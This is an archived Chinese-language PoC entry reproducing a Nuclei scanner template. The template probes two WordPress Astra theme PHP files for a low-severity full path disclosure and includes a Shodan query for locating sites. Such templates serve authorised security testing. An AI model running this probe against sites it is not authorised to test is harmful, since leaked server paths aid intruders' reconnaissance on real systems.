---
title: 'wp-astra-fpd: WordPress Astra - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Astra
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-fpd.yaml
biupoc_url: https://poc.biu.life/ti/vTcUFd6E2pqhQdBum1h6Wv3NWyX6WgCoaJBExRB5IyD62pZE-CpmkdvWqdQeTwxLnTceAqe53zRTD6IM7Bl6Up_Z-13md3lVpFk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-sites-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20159664052
- https://s4e.io/tools/wordpress-astra-full-path-disclosure-scanner
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-astra-full-path-disclosure_28524
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-astra-fpd: WordPress Astra - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vTcUFd6E2pqhQdBum1h6Wv3NWyX6WgCoaJBExRB5IyD62pZE-CpmkdvWqdQeTwxLnTceAqe53zRTD6IM7Bl6Up_Z-13md3lVpFk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Astra
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Astra Theme files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-astra-fpd

info:
  name: WordPress Astra - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Astra Theme files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/themes/astra/
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"/themes/astra/"
  tags: debug,wp,wp-theme,wordpress,fpd,vuln,astra

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/astra/assets/svg/logo-svg-icons/icons-v6-0.php"
      - "{{BaseURL}}/wp-content/themes/astra/inc/addons/scroll-to-top/class-astra-scroll-to-top.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/themes/astra/")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 490a004630440220152bf49d351ed6c40a706e9e855fb87d17ff3262fcafe205ff47067e9f80245a022022b43cad366805d4d6096b394814ca65506d54171967155394e64b678c2c99fa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-astra-fpd-wordpress-astra-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-astra-fpd-wordpress-astra-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-sites-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20159664052
- https://s4e.io/tools/wordpress-astra-full-path-disclosure-scanner
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-astra-full-path-disclosure_28524
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
